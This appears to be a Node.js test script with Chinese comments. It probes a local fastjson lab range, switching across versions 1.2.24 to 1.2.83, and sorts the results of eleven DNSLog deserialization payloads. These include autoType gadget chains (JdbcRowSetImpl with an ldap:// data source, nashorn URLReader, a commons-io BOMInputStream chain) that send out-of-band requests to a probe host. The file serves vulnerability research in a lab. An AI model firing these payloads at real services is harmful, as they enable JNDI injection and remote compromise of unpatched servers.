// DNSLog payload 版本差异 —— 第二轮：修正格式后的精确探测
// 判据（按证据强度排序）：
//   DNS-TRIGGERED : 异常消息里出现探针主机名，或 UnknownHostException / ConnectException
//   BLOCKED       : autoType is not support / safeMode
//   NO-CTOR       : default constructor not found（类加载了但 fastjson 无法实例化）
//   PARSED        : 解析成功但未发起网络请求
const BASE = process.env.BASE_URL || 'http://127.0.0.1:7080';
const HOST = 'p' + Date.now().toString(36) + '.dnslog.invalid';

// InetAddress/InetSocketAddress 在 fastjson 里走专用反序列化器，
// 直接给字符串会被 stringVal() 读取，所以试多种形态。
const CANDIDATES = [
  ['InetAddress(str)', `{"@type":"java.net.InetAddress","val":"${HOST}"}`],
  ['InetAddress(plain)', `{"@type":"java.net.InetAddress","${HOST}"}`],
  ['Inet4Address(val)', `{"@type":"java.net.Inet4Address","val":"${HOST}"}`],
  ['InetSocketAddress(addr+port)', `{"@type":"java.net.InetSocketAddress","address":{"@type":"java.net.InetAddress","val":"${HOST}"},"port":80}`],
  ['URL(openConnection)', `{"@type":"java.net.URL","val":"http://${HOST}/"}`],
  ['URLReader(http)', `{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://${HOST}/"}`],
  ['BOM+URLReader(http)', `{"x":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://${HOST}/"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"@type":"org.apache.commons.io.ByteOrderMark","charsetName":"UTF-8","bytes":[70]}]}}`],
  ['JdbcRowSetImpl(no autoCommit)', `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://${HOST}/x"}`],
  ['JdbcRowSetImpl(autoCommit)', `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://${HOST}/x","autoCommit":true}`],
  ['Throwable+InetAddress', `{"@type":"java.lang.Exception","@type":"com.alibaba.fastjson.JSONException","x":{"@type":"java.net.InetAddress","val":"${HOST}"}}`],
  ['AutoCloseable+URLReader', `{"@type":"java.lang.AutoCloseable","@type":"jdk.nashorn.api.scripting.URLReader","url":"http://${HOST}/"}`],
];

function classify(text) {
  const t = text || '';
  if (t.includes(HOST)) return 'DNS-TRIGGERED';
  if (/UnknownHostException|ConnectException|NoRouteToHost|connect timed out|Read timed out|UnresolvedAddress/i.test(t)) return 'DNS-TRIGGERED';
  if (/autoType is not support|not support autoType/i.test(t)) return 'BLOCKED';
  if (/safeMode|safe mode/i.test(t)) return 'BLOCKED(safeMode)';
  if (/default constructor not found/i.test(t)) return 'NO-CTOR';
  if (/"success":true/.test(t)) return 'PARSED';
  return 'OTHER';
}

async function req(m, p, b) {
  const r = await fetch(BASE + p, { method: m, headers: { 'Content-Type': 'application/json' }, body: b === undefined ? undefined : JSON.stringify(b) });
  return r.json();
}

async function switchTo(fj) {
  const before = await req('GET', '/api/range/version');
  await req('POST', '/api/runtime/switch', { javaId: 'jdk8', fastjsonVersion: fj, commonsIoVersion: '2.6', mysqlVersion: '5.1.47' });
  const dl = Date.now() + 150000;
  while (Date.now() < dl) {
    try { const v = await req('GET', '/api/range/version'); if (v.fastjsonVersion === fj && v.pid !== before.pid) return v; } catch (_) {}
    await new Promise(r => setTimeout(r, 250));
  }
  throw new Error('timeout ' + fj);
}

async function runPoc(payload) {
  const r = await req('POST', '/api/poc/run', { scenarioId: 'expert', endpoint: '/api/parse', payload });
  return r.parseResult || r.output || JSON.stringify(r);
}

(async () => {
  const versions = ['1.2.24', '1.2.47', '1.2.68', '1.2.80', '1.2.83'];
  const res = {};
  for (const fj of versions) {
    await switchTo(fj);
    res[fj] = {};
    for (const [n, p] of CANDIDATES) {
      let out; try { out = await runPoc(p); } catch (e) { out = 'ERR ' + e.message; }
      res[fj][n] = { v: classify(out), raw: out.replace(/\s+/g, ' ').slice(0, 200) };
    }
  }
  const names = CANDIDATES.map(c => c[0]);
  console.log('probe host: ' + HOST + '\n');
  console.log('payload'.padEnd(32) + versions.map(v => v.padEnd(16)).join(''));
  console.log('-'.repeat(32 + 16 * versions.length));
  for (const n of names) {
    console.log(n.padEnd(32) + versions.map(v => (res[v][n].v || '').padEnd(16)).join(''));
  }
  console.log('\n### 每个 payload 的原始消息（用于核对判据）###');
  for (const n of names) {
    console.log('\n-- ' + n);
    for (const v of versions) console.log('   ' + v + ': ' + res[v][n].raw);
  }
})();
